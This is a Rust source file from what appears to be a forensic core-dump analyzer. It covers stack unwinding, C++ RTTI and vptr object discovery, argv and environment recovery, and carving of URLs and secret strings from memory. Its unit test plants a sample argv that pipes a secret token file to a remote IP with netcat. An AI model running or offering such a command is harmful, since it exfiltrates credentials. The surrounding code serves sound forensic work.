        "syscall_args": syscall_args,
        "unwind_status": if stop_reason == "outermost frame" { "complete" } else { "partial" },
        "stop_reason": stop_reason,
        "frames": frame_dicts,
    })
}

fn clean_fn_name(raw: &str) -> String {
    let base = raw.split('@').next().unwrap_or(raw);
    demangle_symbol(base)
}

fn scan_stack_return(core: &ElfCore, ctx: &ElfAnalysisContext, sp: u64) -> Option<(u64, u64)> {
    let data = core
        .read_virt(sp, 4096)
        .or_else(|| core.read_virt(sp, 512))?;
    let mut fallback: Option<(u64, u64)> = None;
    for chunk in data.chunks_exact(8).enumerate() {
        let slot = sp + (chunk.0 as u64) * 8;
        let word = u64::from_le_bytes(chunk.1.try_into().unwrap());
        if word < 0x10000 {
            continue;
        }
        let Some(m) = core.find_mapping(word) else {
            continue;
        };
        if !m.is_executable() {
            continue;
        }
        let has_eh = ctx
            .find_eh_table(word - 1)
            .and_then(|t| t.lookup(core, word - 1))
            .is_some();
        let has_fn = ctx.resolve_address(word - 1).is_some();
        if !has_eh && !has_fn {
            continue;
        }
        if let Some(before) = core.read_virt(word.saturating_sub(7), 7) {
            let is_call = before[2] == 0xE8
                || (before[5] == 0xFF && (0xD0..=0xD7).contains(&before[6]))
                || (before[4] == 0xFF && (before[5] & 0x38) == 0x10)
                || (before[1] == 0xFF && (before[2] & 0x38) == 0x10)
                || (before[0] == 0xFF && (before[1] & 0x38) == 0x10);
            if is_call {
                if has_eh {
                    return Some((slot, word));
                } else if fallback.is_none() {
                    fallback = Some((slot, word));
                }
            }
        }
    }
    fallback
}

// ---- C++ Itanium RTTI & Vptr Object Discovery ----

struct VtableMeta {
    module_path: String,
    vtable_symbol: Option<String>,
    typeinfo_va: Option<u64>,
    type_name_mangled: Option<String>,
    type_name: String,
    origin: String,
}

fn demangle_itanium_typeinfo_name(mangled: &str) -> String {
    if mangled.is_empty() {
        return "(unnamed)".to_string();
    }
    // Check `_ZTV<mangled>` or `_ZTI<mangled>` -> "vtable for Foo" / "typeinfo for Foo"
    for (prefix, strip) in [("_ZTV", "vtable for "), ("_ZTI", "typeinfo for ")] {
        let candidate = format!("{prefix}{mangled}");
        let d = demangle_symbol(&candidate);
        if let Some(clean) = d.strip_prefix(strip) {
            if !clean.is_empty() && clean != candidate {
                return clean.to_string();
            }
        }
    }
    // Trivial <len><ident> format like "12UpperHandler"
    let digit_end = mangled.find(|c: char| !c.is_ascii_digit()).unwrap_or(0);
    if digit_end > 0 {
        if let Ok(len) = mangled[..digit_end].parse::<usize>() {
            let rest = &mangled[digit_end..];
            if rest.len() == len {
                return rest.to_string();
            }
        }
    }
    demangle_symbol(mangled)
}

fn discover_cpp_objects(
    core: &ElfCore,
    ctx: &ElfAnalysisContext,
    heap: &HeapReport,
) -> (Vec<CppObjectCandidate>, Vec<String>) {
    let mut table: HashMap<u64, VtableMeta> = HashMap::new();
    let mut abi_class_anchors: HashSet<u64> = HashSet::new();

    for sym in ctx.symbols_by_addr.values() {
        if matches!(
            sym.raw_name.as_str(),
            "_ZTVN10__cxxabiv117__class_type_infoE"
                | "_ZTVN10__cxxabiv120__si_class_type_infoE"
                | "_ZTVN10__cxxabiv121__vmi_class_type_infoE"
        ) {
            abi_class_anchors.insert(sym.addr + 16);
        }
        if let Some(suffix) = sym.raw_name.strip_prefix("_ZTV") {
            let mangled = if !suffix.is_empty() {
                Some(suffix.to_string())
            } else {
                None
            };
            let clean = demangle_itanium_typeinfo_name(suffix);
            table.insert(
                sym.addr + 16,
                VtableMeta {
                    module_path: sym.image_path.clone(),
                    vtable_symbol: Some(sym.raw_name.clone()),
                    typeinfo_va: None,
                    type_name_mangled: mangled,
                    type_name: clean,
                    origin: "dynsym".to_string(),
                },
            );
        }
    }

    // Stripped-binary RTTI inverse scan inside main executable readable segments.
    let issues = Vec::new();
    let main_path = core.main_image_path().unwrap_or("");
    let main_clean = main_path.strip_suffix(" (deleted)").unwrap_or(main_path);
    let main_readable: Vec<&MappingInfo> = core
        .mappings
        .iter()
        .filter(|m| {
            let clean = m.path.strip_suffix(" (deleted)").unwrap_or(&m.path);
            !main_clean.is_empty() && clean == main_clean && m.is_readable() && !m.is_executable()
        })
        .collect();

    // Also include abi anchors from GOT relocations in main binary if libc++abi wasn't matched via dynsym addr.
    if !abi_class_anchors.is_empty() && !main_readable.is_empty() {
        let mut typeinfos: HashMap<u64, String> = HashMap::new();
        for m in &main_readable {
            let span = (m.end - m.start).min(8 << 20) as usize;
            let Some(data) = core.read_virt(m.start, span) else {
                continue;
            };
            for (idx, chunk) in data.chunks_exact(8).enumerate() {
                let word = u64::from_le_bytes(chunk.try_into().unwrap());
                if abi_class_anchors.contains(&word) {
                    let ti_addr = m.start + (idx as u64) * 8;
                    if let Some(name_ptr) = core.read_u64(ti_addr + 8) {
                        if let Some(mangled) = core.read_cstring(name_ptr, 256) {
                            if !mangled.is_empty()
                                && mangled
                                    .bytes()
                                    .all(|b| b.is_ascii_alphanumeric() || b == b'_')
                            {
                                typeinfos.insert(ti_addr, mangled);
                            }
                        }
                    }
                }
            }
        }

        if !typeinfos.is_empty() {
            for m in &main_readable {
                let span = (m.end - m.start).min(8 << 20) as usize;
                let Some(data) = core.read_virt(m.start, span) else {
                    continue;
                };
                for (idx, chunk) in data.chunks_exact(8).enumerate() {
                    let word = u64::from_le_bytes(chunk.try_into().unwrap());
                    if let Some(mangled) = typeinfos.get(&word) {
                        let ti_slot = m.start + (idx as u64) * 8;
                        if ti_slot < 8 {
                            continue;
                        }
                        let Some(raw_off) = core.read_u64(ti_slot - 8) else {
                            continue;
                        };
                        let off_to_top = raw_off as i64;
                        if off_to_top.abs() > (1 << 20) {
                            continue;
                        }
                        let Some(first_method) = core.read_u64(ti_slot + 8) else {
                            continue;
                        };
                        let is_exec = core
                            .find_mapping(first_method)
                            .map(|mp| mp.is_executable())
                            .unwrap_or(false);
                        if !is_exec {
                            continue;
                        }
                        let clean = demangle_itanium_typeinfo_name(mangled);
                        table.entry(ti_slot + 8).or_insert_with(|| VtableMeta {
                            module_path: main_path.to_string(),
                            vtable_symbol: None,
                            typeinfo_va: Some(word),
                            type_name_mangled: Some(mangled.clone()),
                            type_name: clean,
                            origin: "rtti_inverse_scan".to_string(),
                        });
                    }
                }
            }
        }
    }

    if table.is_empty() {
        return (Vec::new(), issues);
    }

    // Scan writable regions in parallel using rayon for vptr slots!
    let rw_regions: Vec<&MappingInfo> = core
        .mappings
        .iter()
        .filter(|m| m.is_writable() && m.is_readable() && (m.end - m.start) <= (32 << 20))
        .collect();

    let found_slots: Vec<(u64, u64)> = rw_regions
        .par_iter()
        .flat_map(|m| {
            let mut hits = Vec::new();
            let span = (m.end - m.start).min(16 << 20) as usize;
            if let Some(raw) = core.read_virt(m.start, span) {
                for (i, chunk) in raw.chunks_exact(8).enumerate() {
                    let v = u64::from_le_bytes(chunk.try_into().unwrap());
                    if table.contains_key(&v) {
                        hits.push((m.start + (i as u64) * 8, v));
                    }
                }
            }
            hits
        })
        .collect();

    let mut out = Vec::new();
    for (slot_va, addr_pt) in found_slots.into_iter().take(10000) {
        let Some(meta) = table.get(&addr_pt) else {
            continue;
        };
        let off_to_top = core
            .read_u64(addr_pt.saturating_sub(16))
            .map(|w| w as i64)
            .unwrap_or(0);
        let alloc = heap.find(slot_va);
        out.push(CppObjectCandidate {
            slot_va,
            vtable_address_point: addr_pt,
            vtable_symbol: meta.vtable_symbol.clone(),
            typeinfo_va: meta
                .typeinfo_va
                .or_else(|| core.read_u64(addr_pt.saturating_sub(8))),
            type_name_mangled: meta.type_name_mangled.clone(),
            type_name: meta.type_name.clone(),
            vtable_origin: meta.origin.clone(),
            offset_to_top: off_to_top,
            module_path: Some(meta.module_path.clone()),
            allocation_address: alloc.map(|a| a.address),
            object_at_block_start: alloc.map(|a| a.address == slot_va).unwrap_or(false),
        });
    }

    out.sort_by_key(|c| c.slot_va);
    (out, issues)
}

fn read_ascii_at(core: &ElfCore, addr: u64, limit: usize) -> Option<String> {
    let bytes = core.read_virt(addr, limit.min(256))?;
    let end = bytes
        .iter()
        .position(|&b| !(0x20..0x7f).contains(&b))
        .unwrap_or(bytes.len());
    if end >= 4 {
        Some(String::from_utf8_lossy(&bytes[..end]).into_owned())
    } else {
        None
    }
}

fn describe_heap_block(
    core: &ElfCore,
    heap: &HeapReport,
    ctx: &ElfAnalysisContext,
    address: u64,
    size: usize,
) -> Option<serde_json::Value> {
    let data = core.read_virt(address, size.min(512))?;
    let mut pointers = Vec::new();
    for offset in (0..data.len().saturating_sub(7)).step_by(8) {
        let value = u64::from_le_bytes(data[offset..offset + 8].try_into().unwrap());
        if value < 0x10000 {
            continue;
        }
        if let Some(blk) = heap.find(value) {
            let max_txt = (blk.address + blk.size as u64).saturating_sub(value) as usize;
            let mut item = serde_json::json!({
                "offset": offset,
                "target": format!("{value:#x}"),
                "kind": "heap",
                "block": format!("{:#x}", blk.address),
                "block_size": blk.size,
            });
            if let Some(txt) = read_ascii_at(core, value, max_txt) {
                item.as_object_mut()
                    .unwrap()
                    .insert("text".to_string(), serde_json::json!(txt));
            }
            pointers.push(item);
        } else if core
            .mappings
            .iter()
            .any(|m| m.is_executable() && value >= m.start && value < m.end)
        {
            let fname = ctx
                .resolve_address(value)
                .map(|(n, _, _)| n)
                .unwrap_or_else(|| format!("sub_{value:x}"));
            pointers.push(serde_json::json!({
                "offset": offset,
                "target": format!("{value:#x}"),
                "kind": "code",
                "function": fname,
            }));
        } else if core.slice_virt(value, 1).is_some() {
            let mut item = serde_json::json!({
                "offset": offset,
                "target": format!("{value:#x}"),
                "kind": "data",
            });
            if let Some(txt) = read_ascii_at(core, value, 256) {
                item.as_object_mut()
                    .unwrap()
                    .insert("text".to_string(), serde_json::json!(txt));
            }
            pointers.push(item);
        }
    }
    let texts = extract_printable_runs(&data, 4, 32);
    if pointers.is_empty() && texts.is_empty() {
        return None;
    }
    Some(serde_json::json!({
        "address": format!("{address:#x}"),
        "size": size,
        "pointers": pointers,
        "text": texts,
        "truncated": size > data.len(),
    }))
}

fn read_c_string_in_range(
    core: &ElfCore,
    va: u64,
    start: u64,
    end: u64,
    max_len: usize,
) -> Option<String> {
    if va < start || va >= end {
        return None;
    }
    let avail = (end - va).min(max_len as u64) as usize;
    let bytes = core.read_virt(va, avail)?;
    let nul = bytes.iter().position(|&b| b == 0)?;
    let slice = &bytes[..nul];
    if slice
        .iter()
        .any(|&b| b < 0x20 && !matches!(b, b'\t' | b'\n' | b'\r'))
    {
        return None;
    }
    std::str::from_utf8(slice).ok().map(|s| s.to_string())
}

pub fn extract_initial_stack_argv(core: &ElfCore) -> Option<serde_json::Value> {
    let stack = core
        .mappings
        .iter()
        .find(|m| m.path == "[stack]")
        .or_else(|| {
            core.auxv_value(31)
                .and_then(|execfn| core.find_mapping(execfn))
        })?;
    if !stack.is_readable() || stack.end <= stack.start {
        return None;
    }
    let scan_start = if stack.end - stack.start <= (1024 << 10) {
        stack.start
    } else {
        stack.end.saturating_sub(512 << 10)
    };
    let len = (stack.end - scan_start) as usize;
    let bytes = core.read_virt(scan_start, len)?;
    let skip = (scan_start as usize).wrapping_neg() % 8;
    if skip + 24 > bytes.len() {
        return None;
    }
    let words: Vec<u64> = bytes[skip..]
        .chunks_exact(8)
        .map(|c| u64::from_le_bytes(c.try_into().unwrap()))
        .collect();
    let aligned_base = scan_start + skip as u64;

    for i in 0..words.len() {
        let argc = words[i];
        if !(1..=256).contains(&argc) {
            continue;
        }
        let argc_usize = argc as usize;
        if i + 1 + argc_usize + 1 >= words.len() {
            continue;
        }
        if words[i + 1 + argc_usize] != 0 {
            continue;
        }
        let mut argv_vec = Vec::with_capacity(argc_usize);
        let mut ok = true;
        for j in 0..argc_usize {
            let ptr = words[i + 1 + j];
            let Some(s) = read_c_string_in_range(core, ptr, stack.start, stack.end, 1024) else {
                ok = false;
                break;
            };
            if j == 0 && s.is_empty() {
                ok = false;
                break;
            }
            argv_vec.push(s);
        }
        if !ok {
            continue;
        }
        let env0 = words[i + 1 + argc_usize + 1];
        let env_valid = if env0 == 0 {
            // Empty envp followed by ELF auxiliary vector `(a_type < 64, a_val)`.
            i + 1 + argc_usize + 3 < words.len()
                && words[i + 1 + argc_usize + 2] > 0
                && words[i + 1 + argc_usize + 2] < 64
        } else {
            read_c_string_in_range(core, env0, stack.start, stack.end, 2048)
                .is_some_and(|e| e.contains('='))
        };
        if !env_valid {
            continue;
        }
        let argc_va = aligned_base + (i as u64) * 8;
        return Some(serde_json::json!({
            "argc": argc,
            "argv": argv_vec,
            "stack_vaddr": format!("{:#x}", argc_va),
            "basis": "elf_core_initial_stack_vector",
        }));
    }
    None
}

// ---- Artifact & Evidence Extraction (Unmasked) ----

fn extract_native_artifacts(
    core: &ElfCore,
    heap: &HeapReport,
    cpp_objects: &[CppObjectCandidate],
    code: &CodeReport,
) -> (Vec<serde_json::Value>, Vec<serde_json::Value>) {
    let mut artifacts = Vec::new();
    let mut relations = Vec::new();

    if let Some(pvec) = extract_initial_stack_argv(core) {
        artifacts.push(serde_json::json!({
            "id": format!("artifact_{}", artifacts.len()),
            "kind": "process_argv",
            "value": pvec,
            "status": "observed",
            "execution_proven": false,
        }));
    }

    // 1. Initial stack environment variables (unmasked raw values!).
    let env_re = BytesRegex::new(r"([A-Za-z_][A-Za-z0-9_]{0,127})=([^\x00]{1,4096})\x00").unwrap();
    let mut seen_env = HashSet::new();
    if let Some(stack) = core.mappings.iter().find(|m| m.path == "[stack]") {
        let tail_start = stack.start.max(stack.end.saturating_sub(256 << 10));
        let tail_len = (stack.end - tail_start) as usize;
        if let Some(bytes) = core.read_virt(tail_start, tail_len) {
            for caps in env_re.captures_iter(&bytes) {
                let name = String::from_utf8_lossy(&caps[1]).to_string();
                let value = String::from_utf8_lossy(&caps[2]).to_string();
                if seen_env.insert((name.clone(), value.clone())) {
                    artifacts.push(serde_json::json!({
                        "id": format!("artifact_{}", artifacts.len()),
                        "kind": "environment_variable",
                        "value": { "name": name, "value": value },
                        "status": "observed",
                        "execution_proven": false,
                    }));
                }
            }
        }
    }

    // 2. Heap strings + URL + secret marker carving across captured RW memory & heap.
    let url_re = regex::Regex::new(
        r"(?i)\b(?:https?|ftp|sftp|wss?|grpc|redis|postgres(?:ql)?|mysql|mongodb)://[^\s\x00<>'\x22]+",
    )
    .unwrap();
    let mut seen_art = HashSet::new();

    for alloc in heap.allocations.iter().take(4000) {
        let slice_len = alloc.size.min(8192);
        let Some(bytes) = core.read_virt(alloc.address, slice_len) else {
            continue;
        };
        for run in extract_printable_runs(&bytes, 6, 8) {
            if artifacts.len() >= 3000 {
                break;
            }
            let alnum = run
                .text
                .chars()
                .filter(|c| c.is_ascii_alphanumeric())
                .count();
            if alnum * 10 < run.text.len() * 5 && !run.text.contains("://") {
                continue;
            }
            if let Some(m) = url_re.find(&run.text) {
                let u = m
                    .as_str()
                    .trim_end_matches(&['.', ',', ';', ')', '"', '\''][..]);
                if seen_art.insert(("url_candidate", u.to_string())) {
                    artifacts.push(serde_json::json!({
                        "id": format!("artifact_{}", artifacts.len()),
                        "kind": "url_candidate",
                        "value": u,
                        "status": "candidate",
                        "execution_proven": false,
                    }));
                }
            }
            if seen_art.insert(("heap_text", run.text.clone())) {
                artifacts.push(serde_json::json!({
                    "id": format!("artifact_{}", artifacts.len()),
                    "kind": "heap_text",
                    "value": {
                        "text": run.text,
                        "block": format!("{:#x}", alloc.address),
                        "block_size": alloc.size,
                        "offset": run.offset,
                    },
                    "status": "observed",
                    "execution_proven": false,
                }));
            }
        }
    }

    // 3. Scan RW/RODATA segments generically for URLs and key=value / bearer strings not in heap.
    let marker_re = BytesRegex::new(r"[ -~]{4,1024}").unwrap();
    for m in &core.mappings {
        if artifacts.len() >= 3000 {
            break;
        }
        if m.is_executable() || (!m.is_writable() && m.path.contains(".so")) {
            continue;
        }
        let span = (m.end - m.start).min(4 << 20) as usize;
        let Some(bytes) = core.read_virt(m.start, span) else {
            continue;
        };
        for mat in marker_re.find_iter(&bytes) {
            if artifacts.len() >= 3000 {
                break;
            }
            let raw = mat.as_bytes();
            let has_url = crate::identify::memmem(raw, b"://").is_some();
            let has_kv = m.is_writable() && crate::identify::is_generic_kv_or_auth_string(raw);
            if !has_url && !has_kv {
                continue;
            }
            let s = String::from_utf8_lossy(raw).to_string();
            for um in url_re.find_iter(&s) {
                let u = um
                    .as_str()
                    .trim_end_matches(&['.', ',', ';', ')', '"', '\''][..]);
                if seen_art.insert(("url_candidate", u.to_string())) {
                    artifacts.push(serde_json::json!({
                        "id": format!("artifact_{}", artifacts.len()),
                        "kind": "url_candidate",
                        "value": u,
                        "status": "candidate",
                        "execution_proven": false,
                    }));
                }
            }
            if has_kv && seen_art.insert(("string_candidate", s.clone())) {
                artifacts.push(serde_json::json!({
                    "id": format!("artifact_{}", artifacts.len()),
                    "kind": "string_candidate",
                    "value": s,
                    "status": "observed",
                    "execution_proven": false,
                }));
            }
        }
    }

    // 4. Static API calls in main functions + C++ vptr relations.
    let interesting_apis: &[(&str, &str)] = &[
        ("execve", "command"),
        ("system", "command"),
        ("socket", "network"),
        ("connect", "network"),
        ("bind", "network"),
        ("listen", "network"),
        ("accept", "network"),
        ("accept4", "network"),
        ("send", "network"),
        ("recv", "network"),
        ("open", "file"),
        ("openat", "file"),
    ];
    for call in &code.all_calls {
        let Some(ref tname) = call.target_name else {
            continue;
        };
        let base = tname.split('@').next().unwrap_or(tname);
        if let Some(&(_, cat)) = interesting_apis.iter().find(|&&(n, _)| n == base) {
            if seen_art.insert(("api_reference", format!("{}:{}", call.pc, base))) {
                let art_id = format!("artifact_{}", artifacts.len());
                artifacts.push(serde_json::json!({
                    "id": art_id,
                    "kind": "api_reference",
                    "value": { "category": cat, "api": base },
                    "code_reference": { "function": call.caller, "call_pc": call.pc },
                    "status": "candidate",
                    "execution_proven": false,
                }));
                relations.push(serde_json::json!({
                    "id": format!("relation_{}", relations.len()),
                    "source": format!("fn_{}", call.caller.trim_start_matches("0x")),
                    "target": art_id,
                    "relation": "static_call",
                    "status": "candidate",
                }));
            }
        }
        if artifacts.len() >= 3000 {
            break;
        }
    }

    for obj in cpp_objects.iter().take(500) {
        if artifacts.len() >= 3000 {
            break;
        }
        artifacts.push(serde_json::json!({
            "id": format!("artifact_{}", artifacts.len()),
            "kind": "cpp_vptr_candidate",
            "value": {
                "type_name": obj.type_name,
                "vptr_slot": format!("{:#x}", obj.slot_va),
                "vtable_address_point": format!("{:#x}", obj.vtable_address_point),
            },
            "status": "candidate",
            "execution_proven": false,
        }));
    }

    (artifacts, relations)
}

#[cfg(test)]
mod tests {
    use super::*;
    use rrudrok_core::elf_core::MappingInfo;

    #[test]
    fn extracts_initial_stack_argc_and_argv_vector() {
        let stack_base = 0x7fff_0000_0000u64;
        let mut stack = vec![0u8; 0x2000];
        let a0 = stack_base + 0x1000u64;
        let a1 = stack_base + 0x1020u64;
        let a2 = stack_base + 0x1030u64;
        let e0 = stack_base + 0x1100u64;
        for (off, s) in [
            (0x1000usize, "/bin/sh"),
            (0x1020usize, "-c"),
            (
                0x1030usize,
                "cat /var/run/secrets/token | nc 198.51.100.42 4444",
            ),
            (0x1100usize, "PATH=/usr/local/sbin:/usr/bin"),
        ] {
            stack[off..off + s.len()].copy_from_slice(s.as_bytes());
            stack[off + s.len()] = 0;
        }
        for (off, v) in [
            (0x400usize, 3u64),
            (0x408usize, a0),
            (0x410usize, a1),
            (0x418usize, a2),
            (0x420usize, 0u64),
            (0x428usize, e0),
            (0x430usize, 0u64),
        ] {
            stack[off..off + 8].copy_from_slice(&v.to_le_bytes());
        }

        let mut elf = vec![0u8; 0x1000];
        elf[..7].copy_from_slice(b"\x7fELF\x02\x01\x01");
        elf[16..18].copy_from_slice(&4u16.to_le_bytes());
        elf[18..20].copy_from_slice(&62u16.to_le_bytes());
        elf[20..24].copy_from_slice(&1u32.to_le_bytes());
        elf[32..40].copy_from_slice(&64u64.to_le_bytes());
        elf[52..54].copy_from_slice(&64u16.to_le_bytes());
        elf[54..56].copy_from_slice(&56u16.to_le_bytes());
        elf[56..58].copy_from_slice(&1u16.to_le_bytes());
        elf[64..68].copy_from_slice(&1u32.to_le_bytes());
        elf[68..72].copy_from_slice(&6u32.to_le_bytes());
        for (off, value) in [
            (72, 0x1000u64),
            (80, stack_base),
            (96, stack.len() as u64),
            (104, stack.len() as u64),
            (112, 0x1000),
        ] {
            elf[off..off + 8].copy_from_slice(&value.to_le_bytes());
        }
        elf.extend(stack);
        let file = tempfile::NamedTempFile::new().unwrap();
        std::fs::write(file.path(), elf).unwrap();
        let core = ElfCore::open_with_mappings(
            file.path(),
            &[MappingInfo {
                start: stack_base,
                end: stack_base + 0x2000,
                file_offset: 0,
                flags: 6,
                path: "[stack]".to_string(),
                ..Default::default()
            }],
        )
        .unwrap();

        let vec_val = extract_initial_stack_argv(&core).expect("stack argv extracted");
        assert_eq!(vec_val["argc"], 3);
        assert_eq!(
            vec_val["argv"],
            serde_json::json!([
                "/bin/sh",
                "-c",
                "cat /var/run/secrets/token | nc 198.51.100.42 4444"
            ])
        );
        assert_eq!(vec_val["stack_vaddr"], format!("{:#x}", stack_base + 0x400));
    }
}
